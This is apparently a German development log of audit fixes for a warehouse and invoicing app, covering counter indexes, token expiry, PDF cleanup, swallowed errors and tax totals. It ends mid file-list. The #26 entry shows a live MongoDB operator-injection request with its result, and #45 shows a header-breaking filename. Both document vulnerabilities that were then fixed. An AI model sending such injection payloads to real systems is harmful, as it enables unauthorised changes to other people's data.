**Problem.** Belegnummern kommen aus persistenten Zählern (§5.3). Der
Unique-Index auf `number_counters.key` trägt dabei die Nebenläufigkeit: legen
zwei Anfragen denselben Zähler gleichzeitig erstmalig an, scheitert eine und
zieht stattdessen regulär hoch. **Ohne ihn bekommen beide dieselbe Nummer.**
Sein Anlegen wurde bei einem Fehler nur geloggt.

**Fix.** Der Start bricht ab. Ein laufender Dienst ohne diesen Schutz ist
schlechter als ein Dienst, der gar nicht erst startet: so fällt der Fehler beim
Deploy auf statt Wochen später beim Steuerberater — und zwei Belege mit
derselben Nummer sind in einer Buchhaltung nicht mehr zu reparieren. Die
Meldung nennt die wahrscheinliche Ursache (Dubletten in der Sammlung) und was
zu tun ist.

Der Index auf `stock_articles` bleibt bewusst weich: dort geht es um zwei
Festpreise für denselben Bestand — ärgerlich, aber heilbar, und der Endpunkt
prüft es ohnehin selbst.

**Betroffene Dateien:** `backend/server.py`,
`backend/tests/test_startindizes.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_startindizes.py` → **4 passed**; ein Test
hält die beiden Indizes gegeneinander, damit die Unterscheidung nicht
verlorengeht. Der Teststand startet unverändert hoch (der Index existiert
dort).

---

### Der Hintergrund-Worker wird festgehalten (Audit-Befund #44) – 2026-09-09

**Problem.** `asyncio.create_task(...)` ohne gehaltene Referenz. asyncio hält
auf laufende Tasks nur eine **schwache** Referenz; ein Task ohne eigene
Referenz kann laut CPython-Doku jederzeit vom Garbage Collector eingesammelt
werden.

Was daran hängt: der Worker schaltet Packing-Items mit fälligem
`scheduled_send_at` von `offen` auf `in_verpackung` und übergibt geplante
Auslagerungen an den Kunden (§5.5a). Stirbt er still, bleibt beides liegen —
und niemand sieht, warum die Ware nicht in der Pickliste auftaucht.

**Fix.** `app.state.scheduler_task = asyncio.create_task(...)`.

**Betroffene Dateien:** `backend/server.py`,
`backend/tests/test_worker_referenz.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_worker_referenz.py` → **2 passed**. Der
zweite Test sucht die **Gattung**: jeder `create_task` im Backend muss seine
Referenz halten — ein künftiger freischwebender Task fällt damit auf.

---

### Content-Disposition und die falsche Reset-Sammlung (Audit-Befunde #45, #47) – 2026-09-09

Zwei kleine Stellen, beide täuschend: die eine baut einen Header von Hand, die
andere leert eine Sammlung, die es nicht gibt.

**#45 — Content-Disposition von Hand gebaut.** Der Header der Kundendateien
wird als Zeichenkette zusammengesetzt. Der Upload nimmt beliebige Dateinamen an
und prüft nur die Endung; ein `re"port.pdf` schloss den `filename="…"`-Wert
vorzeitig, und der Rest des Namens landete als eigenes Header-Feld — der
Browser bekam einen kaputten Header und speicherte unter irgendetwas.
`logistics.py` und `invoices.py` machen es über `FileResponse` richtig.

Der ASCII-Teil wird jetzt von `"`, `\`, `;`, CR und LF befreit. Der echte Name
mit Umlauten steht weiterhin in `filename*=UTF-8''…` (RFC 5987) — der
ASCII-Teil ist nur der Rückfall für alte Clients.

**#47 — Reset leerte die falsche Sammlung.** `db.counters` gibt es nicht; die
Nummernvergabe benutzt `number_counters` (§5.3). Nach einem Datenbank-Reset lief
die Zählung also weiter, während der Kommentar „start fresh" das Gegenteil
behauptete.

> **Zurückgesetzt wird nur, wenn die Belege wirklich weg sind.** Sonst bekämen
> verbliebene und neue Belege dieselben Nummern — schlimmer als eine
> weiterlaufende Zählung. `_BELEGSAMMLUNGEN` listet die zehn Sammlungen mit
> laufender Nummer; ein Test hält sie gegen `collections_to_clear`, damit die
> Bedingung nicht stillschweigend nie greift. Die Antwort sagt jetzt auch,
> was passiert ist („Belegnummern beginnen wieder bei 1" bzw. „laufen weiter").

**Betroffene Dateien:** `backend/routes/customer_files.py`,
`backend/routes/settings.py`, `backend/tests/test_reset_und_header.py` (neu),
`AUDIT.md`.

**Verifikation.** `pytest tests/test_reset_und_header.py` → **10 passed**. Die
Suiten `settings_guard` und `print_file_selection` laufen unverändert
(39 passed).

---

### Nummer erst nach der Prüfung, keine 500er auf leeren Feldern (Audit-Befunde #42, #43) – 2026-09-09

**#42.** Angebots-, Projekt- und Rechnungsnummer wurden **vor** der
Validierung gezogen. Ein unvollständiges Item endet in einem 422 — und dann
war die Nummer schon verbraucht. Lückenlos ist der Nummernkreis ohnehin nicht
(Löschen reißt bewusst eine Lücke, §5.3), aber eine vermeidbare Lücke ist keine
gute Lücke. Die Nummern kommen jetzt, wenn nichts mehr fachlich scheitern kann.

> **Über die API ist der 422 heute gar nicht mehr auslösbar**: was
> `SalesQuote(**quote)` bzw. `InvoiceItem(**item_dict)` abweisen würde, fängt
> schon das Request-Modell ab. Die Vorabvalidierung steht trotzdem dort (sie
> fängt, was `build_quote_item` aus einer gültigen Eingabe macht), und die
> Reihenfolge ist die Zusicherung für den Fall, dass die Modelle wieder
> auseinanderlaufen. Deshalb prüfen die Tests hier die **Reihenfolge im
> Quelltext** und zusätzlich, dass die Nummernvergabe im Normalfall
> fortlaufend bleibt — ein Integrationstest, der den 422 provoziert, wäre eine
> Behauptung ohne Deckung.

**#43.** `original_invoice["customer_id"]` wirft einen `KeyError`, und
`it.get("quantity", 0) / 1000` einen `TypeError`, sobald das Feld `null` ist —
und `quantity` wie `price_per_1000` sind im Modell `Optional`. Beides kam als
**500** heraus: aus dem Storno, aus der Schlussrechnung und aus jeder
Zahlungsinformation mit einer solchen Position.

> **Ein leerer Kunde bleibt bewusst erlaubt.** Der erste Entwurf warf dafür
> einen 400 — und schnitt damit drei bestehende Abläufe ab (Storno,
> Gutschrift und Schlussrechnung auf Rechnungen mit `customer_id: ""`, wie sie
> im Bestand vorkommen). Der Befund war der **Absturz**, nicht die fehlende
> Pflichtangabe; die gehört zum Löschkonzept (#18).

**Betroffene Dateien:** `backend/routes/sales.py`, `backend/routes/invoices.py`,
`backend/tests/test_nummer_und_null.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_nummer_und_null.py` → **4 passed**. Die
Rechnungs- und Verkaufs-Suiten (`invoice_status_guards`, `skonto_teilzahlung`,
`quote_status_guards`) laufen unverändert: 45 passed — sie waren es auch, die
den zu strengen 400 aufgedeckt haben.

---

### Fehlermeldungen und das Vertreterfeld (Audit-Befunde #46, #48) – 2026-09-09

**#46 — Fehlermeldungen.** Der Befund nannte zwei Stellen: `str(e)` von Resend
bis zum Client, und die **Webhook-URL** samt ganzer Make.com-Antwortbodies im
Log. Beides ist mit #2 (Maskierung, URL aus dem Code) und #16 (Fehlertext auf
300 Zeichen gekürzt, vollständig nur ins Log) bereits erledigt.

Beim Nachprüfen fand der neue Test noch eine dritte Stelle: bei einem
inaktiven Make.com-Szenario reichte `logistics.py` den **ungekürzten**
Antwortbody als `{"raw_response": response.text}` an den Client durch. Im
Normalfall steht dort „Accepted", im Fehlerfall aber auch mal eine ganze
Fehlerseite des Anbieters. Jetzt auf 200 Zeichen gekürzt.

> **Was bleiben darf**, sind Meldungen über die *Eingabe des Aufrufers*:
> „Ungültiges Datumsformat: …", „Angebot unvollständig: …", „Formel 2 lässt
> sich nicht auswerten: …". Die beschreiben, was der Client geschickt hat,
> nicht wie der Server innen aussieht — und ohne sie sucht der Anwender im
> Dunkeln. Der Test führt sie als Ausnahmeliste, damit die Unterscheidung
> sichtbar bleibt.

**#48 — `sales_representative`: geprüft, bewusst nicht entfernt.** Der Befund
sagt, das Feld werde „im Backend nur beim Reset genullt, sonst nirgends
verwendet". Für das Backend stimmt das — für die Anwendung nicht: die
Kundenmaske hat ein Eingabefeld dafür
(`customer-detail/CustomerSettingsSection.js`), zeigt den Wert an und speichert
ihn. Es ist also kein totes Feld, sondern ein gepflegtes Stammdatum.

Es zu löschen hieße, eingegebene Kundendaten zu verwerfen — für eine
Aufräumarbeit ein zu hoher Preis. Die saubere Alternative aus dem Befund (auf
`user_id` des Vertreters umstellen) ist eine Modell- und Datenmigration samt
Oberfläche, also **kein S**.

Was stattdessen zählt: das Feld steht bereits im Dateninventar (AUDIT.md C.1)
und hängt am Kundendatensatz — es wird mit dem Kunden gelöscht und gehört
damit ins Löschkonzept (#18), nicht in eine stille Feldentfernung. **Die
Entscheidung, es abzuschaffen oder auf einen Nutzerbezug umzustellen, gehört
dem Betreiber.**

**Betroffene Dateien:** `backend/routes/logistics.py`,
`backend/tests/test_fehlermeldungen.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_fehlermeldungen.py` → **5 passed**. Der
Sucher über `routes/` und `services/` meldet jede Stelle, die einen
Ausnahmetext an den Client gibt, jede unmaskierte Webhook-URL im Log und jeden
ungekürzten Antwortbody — er hat die dritte Stelle selbst gefunden.

---

### Erzeugte PDFs bleiben nicht liegen (Audit-Befund #34) – 2026-09-09

**Problem.** Jede Beleg-PDF-Erzeugung schreibt nach `/tmp/…` und lieferte die
Datei über `inline_pdf` aus — **ohne sie danach zu entfernen**. Ein
Rechnungs-PDF trägt Namen und Anschrift des Kunden; die Dateien sammelten sich
unbegrenzt an, tauchten in keiner Löschkaskade auf und standen in keinem
Backup-Konzept.

Dazu die zweite Hälfte: `/tmp/einvoices` lag im **persistenten** Volume
`pdf_temp` — dort überlebten Rechnungs-PDFs jeden Neustart.

**Fix.**

1. `inline_pdf` hängt einen `BackgroundTask` an, der die Datei nach dem
   Ausliefern entfernt. Ein fehlender Pfad und ein `OSError` werden geschluckt
   — das Aufräumen darf nie die Antwort kippen. Alle sechs Aufrufer (Angebot,
   AB, Bestellung, Laufzettel ×2, Mahnung) profitieren auf einen Schlag.
2. **`build_zugferd_pdf` ist ersatzlos entfallen.** Sie war die einzige Stelle,
   die nach `/tmp/einvoices` schrieb — und hatte **keinen einzigen Aufrufer**:
   der Download baut das PDF längst im Speicher (`build_zugferd_pdf_bytes`).
3. Das Volume `pdf_temp` ist aus `docker-compose.server.yml` raus. Der
   Altbestand bleibt beim Betreiber liegen, bis er ihn entfernt; der Befehl
   dafür steht als Kommentar an der Stelle: `docker volume rm wawi_pdf_temp`.

**Betroffene Dateien:** `backend/routes/helpers/responses.py`,
`backend/einvoice_generator.py`, `docker-compose.server.yml`,
`backend/tests/test_pdf_aufraeumen.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_pdf_aufraeumen.py` → **8 passed**. Der
entscheidende Test liefert eine echte Antwort über einen `TestClient` aus und
prüft danach beides: der Inhalt kam heil an **und** die Datei ist weg. Die
Beleg-Routen selbst lassen sich hier nicht durchspielen — sie erzeugen das PDF
mit WeasyPrint, und dem fehlt auf diesem Rechner das passende Pango.

Genau das erklärt auch die zwei zusätzlichen Fehler im A/B-Vergleich der
PDF-Suiten (9 gegen 7): `test_quote_pdf_generation` und
`test_ab_pdf_generation_no_errors` **überspringen sich auf der leeren
Basis-Datenbank** („No sales quotes found") und laufen auf der Testdatenbank
in genau diesen Pango-Fehler. Datenabhängig, keine Regression.

**Operator-Schritt beim nächsten Deploy:** `docker volume rm wawi_pdf_temp`
(nach dem Neustart des Stacks, das Volume ist dann nicht mehr eingebunden).

---

### Ein abgelaufener Token meldet ab (Audit-Befund #36) – 2026-09-09

**Problem.** Zwei axios-Instanzen mit demselben Request-Interceptor — eine in
`utils/apiClient.js`, eine in `App.js` — und **keine** von beiden hatte einen
Response-Interceptor. Nach 24 Stunden lief der Token ab, und der Nutzer blieb
in einer Shell, die aussah, als wäre er angemeldet: Dropdowns leer, Speichern
ohne sichtbaren Fehler (#38), keine Erklärung.

Nebenbei liefen die beiden Instanzen mit **verschiedenen Regeln** für die
Basisadresse: `App.js` nahm `REACT_APP_BACKEND_URL` immer, `apiClient.js` nur
im Entwicklungsmodus. Im heutigen Betrieb fällt das nicht auf (die Variable ist
leer), bei einem bewusst auf eine andere Adresse gebauten Frontend schon.

**Fix.** Eine Instanz, und ein Response-Interceptor darin:

```js
if (fehler.response?.status === 401) {
  localStorage.removeItem('token');
  localStorage.removeItem('user');
  window.location.replace('/login?sitzung=abgelaufen');
}
```

- **Nur 401.** Fehlende Rechte sind seit #3 ein `403` und dürfen niemanden
  hinauswerfen.
- **`/login`, nicht `/`.** Unter `/` steht die Marketing-Seite; der Hinweis
  wäre dort versteckt.
- **`replace`, nicht `assign`.** Sonst führt der Zurück-Knopf wieder in die
  tote Shell.
- Der Fehler wird trotzdem weitergereicht, damit die aufrufende Stelle ihren
  `catch` sieht.
- Die Anmeldeseite erklärt den Rauswurf („Ihre Sitzung ist abgelaufen") —
  sonst stünde der Nutzer wortlos wieder vor dem Formular und hielte es für
  einen Fehler.

**Betroffene Dateien:** `frontend/src/utils/apiClient.js`,
`frontend/src/App.js`, `frontend/src/components/LoginForm.js`,
`backend/tests/test_frontend_auth.py` (neu), `AUDIT.md`.

**Verifikation.** `npx craco build` meldet „Compiled successfully";
`pytest tests/test_frontend_auth.py` → **8 passed**.

**Im Browser durchgespielt** (der Build hinter einem Server, der `/api` an
einen Teststand durchreicht): mit einem untauglichen Token im `localStorage`
`/dashboard` aufgerufen →

| | |
|---|---|
| URL danach | `/login?sitzung=abgelaufen` |
| `localStorage.token` | `null` |
| `localStorage.user` | `null` |
| Anmeldeseite | zeigt „Ihre Sitzung ist abgelaufen. Bitte melden Sie sich erneut an." |

Eine anschließende normale Anmeldung führt unverändert ins Dashboard.

---

### Der Ordner-Klick schickt nur den Ordner (Audit-Befund #38) – 2026-09-09

**Problem.** `assignToFolder` schickte das komplette, lokal
zwischengespeicherte Anfrage-Objekt als PUT zurück:

```js
await apiClient.put(`/sales-inquiries/${id}`, { ...inquiry, folder_id })
```

Hatte ein Kollege die Anfrage inzwischen geändert, überschrieb der
**Ordner-Klick seine Positionen** mit dem alten Stand — lautlos, denn der
Aufruf endete auf `catch {}`. Die Einkaufsanfrage machte es schon richtig
(nur `{folder_id}`); dort fehlte nur die Fehlermeldung.

**Fix.** `PATCH /sales-inquiries/{id}/folder` — ein Feld, ein Zweck. Der
Ordner wird dabei wie überall auf Sichtbarkeit geprüft (#30), und `folder_name`
setzt der Server, nicht der Client.

**Die stummen `catch`-Blöcke.** Neun Stellen, in zwei Klassen behandelt:

| Fall | Behandlung |
|---|---|
| Nutzeraktion (Ordner zuweisen) | Toast mit dem Servertext |
| Ladefunktion (Lieferanten, Produkteinstellungen, Geschäftsregeln) | `console.error` — ein Toast je Liste wären drei auf einmal |
| optionale Nachladung **innerhalb** eines äußeren `try` | `console.error` — die Seite funktioniert weiter, aber der Grund gehört ins Log |

Ein stumm gescheiterter Ladevorgang hinterlässt ein leeres Auswahlfeld ohne
Erklärung — zusammen mit dem abgelaufenen Token (#36) war das genau die
Situation, in der die Anwendung „einfach nichts tut".

**Betroffene Dateien:** `backend/routes/sales.py`,
`frontend/src/components/sales/salesinquiry/useSalesInquiries.js`,
`frontend/src/components/purchase/purchase-inquiries/usePurchaseInquiries.js`,
`frontend/src/components/article-detail/useArticleDetail.js`,
`frontend/src/components/purchase/PurchaseInquiryDetailPage.js`,
`frontend/src/components/sales/quote/RunningSheetModal.js`,
`frontend/src/components/sales/SalesInquiryDetailPage.js`,
`frontend/src/components/sales/SalesQuoteDetailPage.js`,
`backend/tests/test_ordner_zuweisung_teilupdate.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_ordner_zuweisung_teilupdate.py` →
**6 passed**, gegen den Stand **ohne** #38 scheitern 3 davon (den Endpunkt gibt
es dort nicht). Der Kern-Test spielt den Fall wirklich durch: alten Stand
laden, den Kollegen etwas ändern lassen, dann mit dem alten Stand den Ordner
klicken — die Änderung des Kollegen bleibt stehen. `npx craco build` meldet
„Compiled successfully".

---

### Fehler werden nicht mehr verschluckt (Audit-Befund #33) – 2026-09-09

Drei Stellen meldeten Erfolg, obwohl etwas schiefgegangen war.

**1. Auto-Rechnung bei „abgeholt".** Jede Ausnahme nur `logging.error`, die
Antwort trotzdem `success: true` **ohne** `invoice_id`. Die Fracht stand auf
abgeholt, eine Rechnung gab es nicht, und niemand erfuhr davon.

> **Der Statuswechsel bleibt bestehen** — die Ware *ist* abgeholt, das lässt
> sich nicht zurückdrehen, nur weil die Rechnung nicht entstand. Der Fehler
> geht jetzt als `invoice_error` mit in die Antwort und vollständig ins Log.

**2. Listen überspringen kaputte Dokumente** per `print` + `continue`. Eine
Rechnung mit einem Legacy-Wert verschwand stumm aus der Liste — während der
DATEV-Export sie roh liest und weiter exportiert. Jetzt `logger.warning` mit
der ID statt `print`.

> **Der Vorschlag aus dem Befund geht hier nicht.** Einen Platzhalter
> (`{"id": …, "_invalid": true}`) mitzuliefern, scheitert an den
> `response_model`-Angaben der drei Endpunkte: ein unvollständiges Objekt
> ließe die **ganze** Liste mit 500 scheitern — schlimmer als der stille
> Ausfall eines Eintrags. Der Eintrag fehlt also weiterhin in der Liste, aber
> er steht im Log, mit ID und Grund.

**3. `reset-database`** ignorierte Fehler von `delete_many` mit `pass`. Jetzt
sammelt der Reset sie in `not_cleared`, meldet `success: false`, wenn etwas
stehen blieb — **und setzt die Belegzähler nur zurück, wenn wirklich alle
Belegsammlungen geleert wurden** (#47). Ohne diese Kopplung hätte ein
teilweise gescheiterter Reset verbliebenen und neuen Belegen dieselben Nummern
gegeben.

**Betroffene Dateien:** `backend/routes/warehouse.py`,
`backend/routes/invoices.py`, `backend/routes/customers.py`,
`backend/routes/suppliers.py`, `backend/routes/settings.py`,
`backend/tests/test_verschluckte_fehler.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_verschluckte_fehler.py` → **10 passed**,
darunter ein Sucher, der jedes verbliebene `print(` in `routes/` meldet. Die
Suiten `settings_guard`, `reset_und_header`, `invoice_status_guards` und
`letzter_admin` laufen unverändert: 82 passed.

---

### Erst markieren, dann anlegen (Audit-Befund #32) – 2026-09-09

**Problem.** Beide Rechnungswege fügten den **neuen** Beleg zuerst ein und
änderten danach das Original — ohne Bedingung und ohne Kompensation. Scheitert
das Update, steht der Storno in der Datenbank, während die Rechnung offen
bleibt; der zweite Klick erzeugt einen **zweiten Storno mit eigener
SR-Nummer**. Dasselbe über `vorkasse_invoice_id` bei der Schlussrechnung.

**Fix.** Reihenfolge umgedreht, und die Bedingung steht im Filter:

```python
markiert = await db.invoices.update_one(
    {"id": invoice_id, "status": {"$ne": "storniert"}, "storno_invoice_id": None},
    {"$set": {"status": "storniert", "storno_invoice_id": storno_invoice.id, ...}})
if markiert.modified_count != 1:
    raise HTTPException(409, "Die Rechnung wurde inzwischen storniert.")
```

Wer als Zweiter kommt, ändert nichts mehr und bekommt einen 409 statt eines
Duplikats. Scheitert danach das Einfügen, wird die Markierung mit dem
**ursprünglichen** Status zurückgenommen — dieselbe Regel wie bei #15.

**Die beiden Fälle in `purchase.py` bleiben bewusst, wie sie sind.** Dort wird
die AB **nach** dem Statuswechsel angelegt; bricht sie ab, steht die Bestellung
auf `ordered` ohne AB — **und ein zweiter Klick heilt das**: der AB-Block läuft
erneut und findet über `existing_conf`, `adopt_orphan_confirmation` und
`order_positions_already_confirmed` (§5.5e) heraus, ob es sie schon gibt. Eine
zweite AB entsteht nicht.

> Die Reihenfolge dort umzudrehen brächte das spiegelbildliche Risiko (eine AB
> ohne bestellte Bestellung) ohne Gewinn — und ginge quer durch einen Endpunkt,
> der in derselben Schreiboperation auch Lieferantenwechsel und Lieferdetails
> erledigt. Ein Test hält fest, woran diese Entscheidung hängt: fallen die drei
> Wächter weg, trägt die Reihenfolge nicht mehr.

**Betroffene Dateien:** `backend/routes/invoices.py`,
`backend/tests/test_belegkette_reihenfolge.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_belegkette_reihenfolge.py` → **6 passed**.
Gegen den Stand **ohne** #32 scheitern die beiden Gleichzeitigkeits-Tests mit
`Codes: [200, 200]` — zwei Stornos zu derselben Rechnung, zwei
Schlussrechnungen zu derselben Vorkasse, jeweils mit verbrauchter Belegnummer.
Die Suiten `storno_invoice`, `vorkasse_schlussrechnung`, `final_invoice_modal`
und `invoice_status_guards` laufen unverändert: 61 passed, dazu der bekannte
PDF-Fehler (Pango).

---

### IDs aus einem dict-Rumpf sind Text, kein Suchausdruck (Audit-Befund #26) – 2026-09-09

**Problem.** Über 30 Endpunkte nehmen ihren Rumpf als rohes `dict`. Eine ID
daraus ging ungeprüft in die Query:

```python
order = await db.purchase_orders.find_one({"id": data["order_id"]})
```

MongoDB nimmt dort nicht nur eine Zeichenkette, sondern auch einen
**Operator**. Live vorgeführt auf dem Stand ohne den Fix — eine Anfrage ganz
**ohne ID**:

```
PUT /api/warehouse/incoming/shift-item
{"order_id": {"$gt": ""}, "item_index": 0, "new_week": 42, "new_year": 2026}
→ {"success": true, "message": "Verschoben von KW None/None nach KW 42/2026"}
```

Verschoben wurde `BEST-2026-00001` — die erste beliebige Bestellung. Mit dem
Fix antwortet dieselbe Anfrage `422 order_id: erwartet wird eine ID als
Zeichenkette`, und die Lieferwoche bleibt stehen.

Der unmittelbare Schaden ist überschaubar (Beleg-IDs sind ohnehin lesbar). Die
**Wirkung** ist es nicht: an diesen Stellen hängen Ist-Mengen, Lieferwochen
und Nachbestellungen. Und ein späterer Filter nach Zuständigkeit wäre so
umgehbar — der Operator sucht sich sein Dokument, bevor die Bedingung greift.

**Fix.** `routes/helpers/ids.py` mit `as_id()` und `optional_id()`, angewandt
an den sechs Stellen in `warehouse.py`, die eine ID aus dem Rumpf in eine
Query geben (Ist-Menge, an die Logistik, Abweichungs-Vorschau,
Abweichungs-Mail, Nachbestellung, KW verschieben).

> **Bewusst keine UUID-Prüfung**, anders als im Befund vorgeschlagen. Nicht
> alle IDs im System sind UUIDs — Artikel- und Positions-IDs aus Altbestand
> und Tests sehen anders aus, und der Produktionsplan setzt seine Eintrags-IDs
> aus mehreren Teilen zusammen (`{po_id}::{supplier_id}::{kw}`). Eine
> Formatprüfung wiese gültige Aufrufe ab, ohne mehr zu schützen: **den Angriff
> schließt allein die Forderung „es muss eine Zeichenkette sein".**

**Betroffene Dateien:** `backend/routes/helpers/ids.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/warehouse.py`,
`backend/tests/test_id_aus_dem_rumpf.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_id_aus_dem_rumpf.py` → **19 passed**,
gegen den Stand **ohne** #26 scheitern alle vier Endpunkt-Tests. Ein Sucher
geht alle Routen durch und meldet jede Stelle, an der ein Wert aus einem
`dict`-Rumpf in eine Query geht — er betrachtet dabei nur **Endpunkte**, nicht
Hilfsfunktionen, die ein bereits geladenes Dokument als `dict` bekommen. Die
Lager- und Muster-Suiten laufen unverändert (40 passed).

---

### Eine gekappte Liste ist nicht mehr still (Audit-Befund #20) – 2026-09-09

**Problem.** `GET /customers` hatte fest `limit(500)` mit
`sort created_at desc`, `GET /articles` ein `limit(500)` **ganz ohne
Sortierung**. Ab dem 501. Datensatz fehlten die ältesten Kunden bzw. beliebige
Produkte in **jedem** Auswahlfeld — für einen Altkunden ließ sich damit kein
Beleg mehr anlegen, und niemand sah, warum. Ein Verpackungshändler mit einigen
Jahren Historie erreicht das.

**Fix.** Drei Teile:

1. **`?q=` sucht serverseitig** (über `suchmuster` aus #27, also escaped) —
   man muss den Stamm nicht mehr komplett laden, um einen alten Kunden zu
   finden. `?skip=`/`?limit=` kommen an den Rest, `limit` ist auf 10.000
   gedeckelt, damit ein `?limit=999999` nicht die ganze Sammlung zieht.
   Die Vorgabe steht bei 2.000 statt 500.
2. **`X-Total-Count` und `X-Truncated`** sagen, dass etwas fehlt — und stehen
   in `expose_headers`, sonst sähe das Frontend sie im Entwicklungs-Setup
   (anderer Origin) gar nicht.
3. **`GET /customers/lookup`** liefert nur, was ein Auswahlfeld braucht: ID,
   Nummer, Name. Der volle Kundensatz trägt Adressen, Ansprechpartner und
   Notizen — für ein Dropdown ist das Ballast.

> **Der Hinweis hängt an einer Stelle**, nicht an 21. Der
> Response-Interceptor des `apiClient` erkennt `X-Truncated` bei *jeder*
> Antwort und feuert ein Ereignis; `App.js` macht daraus einen Toast
> („Von 1.200 Einträgen unter /customers sind 2.000 geladen…"). Einmal je
> Sitzung und Pfad — derselbe Hinweis bei jedem Seitenwechsel wäre nur noch
> Rauschen.

**Was offen bleibt.** Die 21 Aufrufstellen im Frontend laden weiterhin die
volle Liste und filtern im Browser. Bis 2.000 Datensätzen ist das richtig und
schnell; darüber sagt die Anwendung jetzt Bescheid, statt zu schweigen. Die
Dropdowns auf `/customers/lookup` mit serverseitiger Suche umzustellen ist der
nächste Schritt — er gehört zur Pagination der Übersichten (#41) und ist dort
besser aufgehoben als hier.

**Betroffene Dateien:** `backend/routes/customers.py`,
`backend/routes/articles.py`, `backend/server.py`,
`frontend/src/utils/apiClient.js`, `frontend/src/App.js`,
`backend/tests/test_listen_kappung.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_listen_kappung.py` → **13 passed**, gegen
den Stand **ohne** #20 scheitern 9 davon. `npx craco build` meldet „Compiled
successfully". Die Suiten `ordner_zuordnung`, `letzter_admin`, `suchmuster`
und `id_aus_dem_rumpf` laufen unverändert: 76 passed.

---

### Ein Betrag je Beleg (Audit-Befund #17) – 2026-09-09

**Problem.** Für dieselbe Rechnung gab es im System zwei Zahlen.

`Invoice.gross_total` summierte schlicht `item.gross_amount` — ohne
Klischeekosten, ohne den Steuerfall des Kunden, mit dem Positions-Steuersatz.
PDF, ZUGFeRD-XML, Rechnungsliste und DATEV rechnen dagegen seit 2026-08-12
über `utils/tax.document_totals` (§5.6). Nachgemessen am steuerfreien
EU-Kunden mit 1.000 € netto und 200 € Klischee:

| | Betrag |
|---|---|
| PDF / XML / DATEV / Rechnungsliste | **1.200,00 €** |
| `payment-info.gross_total` | **1.190,00 €** |

Der Kunde bekommt eine Rechnung über 1.200 €, das System erwartet 1.190. Die
volle Überweisung ließ **−10,00 €** stehen — eine Rechnung, die nie zugeht.
Daran hingen die Skontobasis, das Mahnwesen (mahnte 1.190 an), die
Provisionsberechnung, die Deckungsprüfung der Vorkasse und die Verrechnung von
Gutschriften.

Dieselbe Lücke lief eine Stufe früher: `utils/pricing.recalculate_totals`
rechnete fest 19 %, und die Sprachtabellen von Angebots- und AB-PDF schrieben
„MwSt. (19%)" in den Text. Ein steuerfreier Kunde bekam also ein Angebot mit
ausgewiesener Mehrwertsteuer, sagte zu — und die Rechnung nannte einen anderen
Endbetrag. Im Frontend rechneten zehn Stellen ebenfalls `subtotal * 0.19`.

**Fix.** Ein Helfer statt einer Property:

```python
async def invoice_totals(db, invoice) -> tuple:   # (netto, steuer, brutto, gruppen)
    kunde = await db.customers.find_one({"id": invoice.get("customer_id")}, …)
    return document_totals(invoice.get("items") or [], kunde,
                           await load_cliche_multipliers(db))
```

> **Warum keine Property.** Der Vorschlag im Befund war, `Invoice.gross_total`
> auf `document_totals` umzustellen. Das kann nicht stimmen: der Steuerfall
> hängt am **Kunden** (`is_vat_free` plus Land der Rechnungsanschrift), und ein
> Pydantic-Modell kennt ihn nicht. Eine Property, die die Datenbank befragen
> müsste, ist keine Property. Der Helfer lädt Kunde und Klischee-Faktoren und
> reicht beides an `document_totals` weiter — an die Funktion also, die PDF,
> XML und DATEV ohnehin benutzen.

Zehn Stellen in `invoices.py` ziehen ihren Betrag jetzt dort: Mahnwesen
(Summe der Überfälligen und die Mahnung selbst), `payment-info`,
`confirm-payment` als Skontobasis, `mark-vorkasse`, die Provision, die
Schlussrechnung und die Gutschrift an vier Stellen.

Dieselbe Umstellung traf die **automatische Rechnung aus dem Warenausgang**
(`warehouse.py`): sie legte ihren `subtotal` als reine Summe der
Positionswerte ab — ohne Klischee und mit festen 19 % — während ihr eigenes
PDF über `document_totals` rechnete.

Für Angebot und AB bekam `recalculate_totals` einen Parameter `customer`; ist
er gesetzt, kommt der Satz aus `resolve_tax_case` statt aus dem Regelsatz.
Die Kunden lädt `helpers/betraege.steuer_kunde` bzw. — für den Listen-Endpunkt
— `steuer_kunden` in **einem** Zugriff für alle Angebote, dieselbe Überlegung
wie bei `load_cliche_multipliers` (§5.4). Die PDF-Vorlagen bauen ihre
Steuerzeile aus dem `TaxCase`; bei Befreiung steht dort der Grund statt eines
Prozentsatzes, auf englischen und türkischen Belegen das neutrale „VAT"/„KDV"
(der Befreiungsgrund aus `utils/tax` ist deutsch).

> **Die Bestellung bleibt bewusst bei 19 %** — `purchase_order.py` und der
> Bestell-PDF. Sie geht an einen **Lieferanten**; `is_vat_free` steht am
> Kunden und sagt über den Einkauf nichts aus. Ein ausländischer Lieferant
> wäre ein Reverse-Charge-Fall, den das System nirgends erfasst — den hier zu
> erfinden wäre keine Korrektur, sondern eine neue Behauptung. Ein Test hält
> die Entscheidung fest, damit sie nicht als Versehen gelesen wird.

Im Frontend ist `utils/taxRate.js` die einzige Stelle: `taxFactorForCustomer`
für das Neuanlage-Formular (dort gibt es noch keinen gespeicherten Beleg) und
`taxFactorFromDocument`, das den Satz aus `subtotal`/`tax_amount` des
**geladenen** Belegs abliest, statt die Regel ein zweites Mal nachzubauen. Die
Regel ist binär, deshalb genügt „steht dort überhaupt eine Steuer".

**Betroffene Dateien:** `backend/routes/helpers/betraege.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/invoices.py`,
`backend/routes/sales.py`, `backend/routes/purchase.py`,
`backend/routes/warehouse.py`, `backend/utils/pricing.py`,
`backend/services/pdf_service.py`, `backend/services/templates/sales_quote.py`,
`backend/services/templates/order_confirmation.py`,
`backend/services/templates/credit_note.py`,
`frontend/src/utils/taxRate.js` (neu),
`frontend/src/components/sales/quote/quoteTotals.js`,
`frontend/src/components/sales/quote/QuoteItemCard.js`,
`frontend/src/components/sales/quote/AddPositionModal.js`,
`frontend/src/components/sales/quote/ApprovalModal.js`,
`frontend/src/components/sales/quote/form/useQuoteForm.js`,
`frontend/src/components/sales/quote/form/QuoteFormView.js`,
